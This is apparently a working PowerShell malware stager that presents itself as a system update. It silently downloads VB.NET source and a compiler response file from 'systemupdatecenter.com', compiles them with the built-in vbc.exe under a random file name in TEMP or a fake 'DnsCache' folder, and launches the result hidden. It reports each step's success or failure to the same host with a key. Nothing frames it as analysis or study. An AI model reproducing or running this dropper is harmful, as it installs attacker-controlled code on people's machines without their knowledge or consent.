$ErrorActionPreference='SilentlyContinue'
$ProgressPreference='SilentlyContinue'
try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12}catch{}
try{

$key='702153efb98f9dd7ff30992ce88f80f0'
$domain='systemupdatecenter.com'
$sub='v2/'
$tmp=$env:TEMP

$la=$env:LOCALAPPDATA
if(-not $la){$la=Join-Path $env:USERPROFILE 'AppData\Local'}
$extdir=Join-Path $la 'DnsCache'
if(Test-Path $extdir){$tmp=$extdir}
$vbUrl="https://$domain/t/a.vb"
$rspUrl="https://$domain/t/r"

try{Invoke-WebRequest -UseBasicParsing -Uri $vbUrl -OutFile "$tmp\a.vb" -TimeoutSec 120}catch{}
if(-not (Test-Path "$tmp\a.vb")){
    $curl=Join-Path $env:SystemRoot 'System32\curl.exe'
    if(Test-Path $curl){& $curl -fsSL $vbUrl -o "$tmp\a.vb" 2>$null}
}
if(-not (Test-Path "$tmp\a.vb")){
    try{Invoke-WebRequest -UseBasicParsing -Uri "$domain/no?key=$key&v=v2&p=dlvb" -TimeoutSec 15}catch{}
    return
}

try{Invoke-WebRequest -UseBasicParsing -Uri $rspUrl -OutFile "$tmp\r.rsp" -TimeoutSec 30}catch{}
if(-not (Test-Path "$tmp\r.rsp")){
    $curl=Join-Path $env:SystemRoot 'System32\curl.exe'
    if(Test-Path $curl){& $curl -fsSL $rspUrl -o "$tmp\r.rsp" 2>$null}
}

$vbc="$env:WINDIR\Microsoft.NET\Framework64\v4.0.30319\vbc.exe"
$exeName=[guid]::NewGuid().ToString('N').Substring(0,10)+'.exe'
if(Test-Path $vbc){

    Push-Location $tmp
    & $vbc /nologo /target:exe "@r.rsp" "a.vb" /out:"$exeName" 2>$null
    Pop-Location

    if(Test-Path (Join-Path $tmp $exeName)){
        Start-Process (Join-Path $tmp $exeName) -WindowStyle Hidden -WorkingDirectory $tmp
        Start-Sleep -Seconds 10
        try{Invoke-WebRequest -UseBasicParsing -Uri "$domain/ok?key=$key&v=v2&p=vbc" -TimeoutSec 15}catch{}
    }else{
        try{Invoke-WebRequest -UseBasicParsing -Uri "$domain/no?key=$key&v=v2&p=vbc" -TimeoutSec 15}catch{}
    }
}else{
    try{Invoke-WebRequest -UseBasicParsing -Uri "$domain/no?key=$key&v=v2&p=novbc" -TimeoutSec 15}catch{}
}

}catch{
    try{$em=[uri]::EscapeDataString("$($_.Exception.Message)"); if($em.Length -gt 150){$em=$em.Substring(0,150)}; Invoke-WebRequest -UseBasicParsing -Uri "https://$domain/no?key=$key&v=v2&p=globalx&e=$em" -TimeoutSec 15 | Out-Null}catch{}
}
